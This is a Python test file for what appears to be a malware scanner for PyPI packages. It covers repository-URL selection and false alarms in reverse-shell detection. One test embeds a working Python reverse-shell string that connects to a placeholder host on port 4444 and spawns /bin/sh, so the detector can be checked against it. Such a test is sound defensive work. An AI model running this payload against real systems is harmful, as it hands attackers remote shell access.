"""Regressions for false alarms found on the benchmark's development split."""
from vigil.analysis.static.collector import Collector
from vigil.analysis.static.python_ast import analyze
from vigil.registry.pypi import pick_repo, repo_root


def rules_of(src: str, ctx: str = "runtime") -> set[str]:
    col = Collector()
    analyze("pkg/mod.py", src, ctx, col)
    return {f.rule for f in col.findings}


def test_sponsor_links_are_not_the_repository():
    urls = {"Funding": "https://github.com/sponsors/hynek", "Source Code": "https://github.com/python-attrs/attrs",
            "Documentation": "https://www.attrs.org/"}
    assert pick_repo(urls) == "https://github.com/python-attrs/attrs"
    assert pick_repo({"GitHub Sponsors": "https://github.com/sponsors/Julian"}) is None
    assert repo_root("https://github.com/o/r/issues/12") == "https://github.com/o/r"
    assert repo_root("https://github.com/o/r.git") == "https://github.com/o/r"
    assert pick_repo({"Issues": "https://github.com/o/r/issues"}, "https://example.org") == "https://github.com/o/r"


def test_fd_redirection_is_not_a_reverse_shell():
    capture = "import os, tempfile\nf = tempfile.TemporaryFile()\nos.dup2(f.fileno(), targetfd)\nos.dup2(f.fileno(), 1)\n"
    assert "IMPACT-REVSHELL" not in rules_of(capture)


def test_real_reverse_shell_still_caught():
    shell = ("import socket, os, pty\ns = socket.socket()\ns.connect(('x.invalid', 4444))\n"
             "os.dup2(s.fileno(), 0)\nos.dup2(s.fileno(), 1)\nos.dup2(s.fileno(), 2)\npty.spawn('/bin/sh')\n")
    assert "IMPACT-REVSHELL" in rules_of(shell)


def test_build_meta_picks_source_repo():
    from vigil.registry.pypi import build_meta
    rel = {"info": {"name": "attrs", "version": "26.1.0", "summary": "x", "home_page": None,
                    "project_urls": {"Funding": "https://github.com/sponsors/hynek",
                                     "Source Code": "https://github.com/python-attrs/attrs", "Homepage": "https://www.attrs.org"}},
           "urls": []}
    proj = {"info": rel["info"], "releases": {"26.1.0": []}}
    m = build_meta(proj, rel, "26.1.0")
    assert m.repository == "https://github.com/python-attrs/attrs"
    assert m.homepage == "https://www.attrs.org"
